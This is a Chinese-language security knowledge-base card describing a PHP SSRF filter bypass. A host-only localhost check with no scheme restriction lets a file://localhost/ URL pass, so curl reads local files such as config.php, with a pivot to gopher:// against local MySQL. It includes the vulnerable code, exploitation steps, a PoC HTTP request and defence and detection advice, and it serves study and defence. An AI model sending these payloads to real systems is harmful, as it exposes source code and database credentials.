---
id: web-generic-ssrf-localhost-host-check-file-localhost-local-file-read
title: SSRF 只允许 parse_url host 为 localhost/127.0.0.1 且不限 scheme：file:/// 因 host=NULL 被拒，改 file://localhost/<绝对路径> 过校验并由 curl 读本机源码与配置
type: scenario
domain: web
path: web/generic/ssrf
technique: ssrf-localhost-only-host-check-file-localhost-local-file-read
tags:
- ssrf
- php
- curl
- file-scheme
- parse-url
- localhost
- file-read
- whitelist-bypass
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1449
  verified_at: '2026-12-21T02:04:22+08:00'
  notes: 已对照原文源码、截图与请求示例核对：safe() 用 parse_url(PHP_URL_HOST) 白名单 localhost/127.0.0.1；file:///etc/passwd 因 host=NULL 回显 NULL+Only access to localhost；file://localhost/绝对路径 通过并由 shell_exec(curl) 读 config.php；后续同规则 gopher://localhost:3306 打本机 MySQL，均与原文一致；卡内 DB 凭据均以占位符脱敏；原文未给组件版本，未设 affected_versions；dedup top 候选为不同机制（单斜杠 host=null 0.926、@ userinfo 白名单域名 0.9135 等），--force 与 dedup_review 成立；未本地复测。
url: /docs/web/generic/ssrf/web-generic-ssrf-localhost-host-check-file-localhost-local-file-read/
draft: false
kb_aliases:
- file://localhost 读本地文件
- host 必须 localhost 的 SSRF
- parse_url host 校验 localhost 绕过
- curl file://localhost
- SSRF 只允许访问 localhost
- 本地 config.php 读取
---

## 一句话结论

SSRF 校验写成「`parse_url($url, PHP_URL_HOST)` 必须等于 `localhost` 或 `127.0.0.1`」后交给 `curl $url`，且不限制 scheme 时：`file:///etc/passwd` 会因 host 为 NULL 被拒，但写成 `file://localhost/<绝对路径>` 时 parse_url 得到的 host 恰是 `localhost`，通过校验；curl 的 file:// 把 localhost 当本机，于是能读本机任意文件（源码、config.php 里的数据库账号口令等）。

## 原理

- 目标代码（host 白名单 + 拼接 curl 命令）：

  ```php
  function safe($url){
      $tmpurl = parse_url($url, PHP_URL_HOST);
      if($tmpurl != "localhost" and $tmpurl != "127.0.0.1"){
          var_dump($tmpurl);
          die("<h1>Only access to localhost</h1>");
      }
      return $url;
  }
  function getUrlContent($url){
      $url = safe($url);
      $url = escapeshellarg($url);
      $pl = "curl ".$url;
      echo $pl;
      $content = shell_exec($pl);
      return $content;
  }
  ```

- `file:///etc/passwd`（空 host）：`parse_url(..., PHP_URL_HOST)` 返回 NULL → `NULL != "localhost" and NULL != "127.0.0.1"` 为真 → 被拒（页面回显 NULL + `Only access to localhost`）。
- `file://localhost/etc/passwd`：host 段就是 `localhost` → 通过校验；URL 交给 `curl` 后，libcurl 的 file:// 处理器把 host 为 localhost（或空）的路径当作本机文件打开，内容原样回显。
- 同一校验对 `gopher://localhost:3306`、`http://localhost:<port>` 同样放行——localhost 上的其它端口/服务全可达；原文先用 `file://localhost/var/www/html/config.php` 读到数据库配置，再 `gopher://localhost:3306` 打本机 MySQL。
- 源码泄露入口：页面 HTML 注释里的 `<!-- index.php?debug=1 -->` 提示 → 访问 `?debug=1` 触发 `show_source(__FILE__)`。
- 根因：校验只认 host、不限制 scheme，也不区分「访问本机网络服务」与「读本机文件」。

## 触发条件

- SSRF 用 `parse_url($url, PHP_URL_HOST)`（或等价解析）做 host 白名单，且只允许 localhost/127.0.0.1；
- 底层用 curl（或 file_get_contents 等支持 file:// 的包装器）且没设 `CURLOPT_PROTOCOLS` 等 scheme 限制；
- 响应能回显抓取结果（shell_exec / curl_exec 的输出）。

## 利用步骤

1. 读源码（或页面注释提示的 `?debug=1` 之类）拿到 SSRF 实现。
2. 试 `file:///etc/passwd` → 回显 NULL + Only access to localhost，说明被 host 校验拦住、需要 host=localhost。
3. 改 `file://localhost/etc/passwd`（同一语义的本地文件）→ 回显文件内容。
4. 读应用源码/配置：`file://localhost/var/www/html/config.php` → 得到 DB 账号（空口令）、库名、端口。
5. 同一 host 规则下换 scheme 打本机服务：`gopher://localhost:3306/...`（见关联卡）。

## PoC

```http
POST / HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

url=file%3A%2F%2Flocalhost%2Fvar%2Fwww%2Fhtml%2Fconfig.php
```

```text
# 回显（示意）：
<?php
$hosts = "localhost"; $dbusername = "..."; $dbpasswd = ""; $dbname = "..."; $dbport = 3306;
function safe($url){ $tmpurl = parse_url($url, PHP_URL_HOST); if($tmpurl != "localhost" and $tmpurl != "127.0.0.1") die(...); }
...
```

## 变体与关联

- 同类 parse_url host 校验绕过：[[web-generic-ssrf-file-scheme-at-userinfo-whitelist-host-local-read]]（白名单域名 + @ userinfo）、[[web-generic-ssrf-php-parse-url-null-host-curl-loopback-read]]（单斜杠 host=null）、[[web-generic-ssrf-php-parse-url-libcurl-multi-at-differential]]（多 @ 差分）、[[web-generic-ssrf-libcurl-file-scheme-query-drop-vs-file-get-contents]]（file:///path?.jpg）。
- 拿到配置后的下一步：[[web-generic-ssrf-curl-gopher-mysql-crafted-empty-password-zip-concat]]（gopher 打本机空口令 MySQL）、[[web-generic-ssrf-curl-gopher-loopback-admin]]。
- 变体：校验若是 `!= localhost or != 127.0.0.1`（or 写错）会变成全拒；若用 strpos/filter_var 等其它判断，绕法另算；`file://localhost` 同样可用于读 `/proc/self/environ`、源码、密钥文件。
- 边界：libcurl 的 file:// 只接受空 host 或 localhost 作为本机（`file://127.0.0.1/...` 等其它 host 通常报错或被当作 UNC 主机）；若校验把 host 规范成 127.0.0.1 才放行，则该形式可能不可用，需要另找空 host 放行（host=null）等路径。

## 检测与防御

- SSRF 出口只允许 http/https 并固定白名单域名；设置 `CURLOPT_PROTOCOLS` 仅 http/https；不要 shell 拼接 curl。
- 不要把「host 是 localhost」当安全边界：本机还有 file://、gopher:// 与各端口服务；敏感配置（DB 口令）不要放 Web 目录且使用非空强口令。
- 检测：请求体出现 `file://`、`gopher://`、`localhost`、超长 URL 编码；Web 进程访问本地敏感文件/3306 等异常。
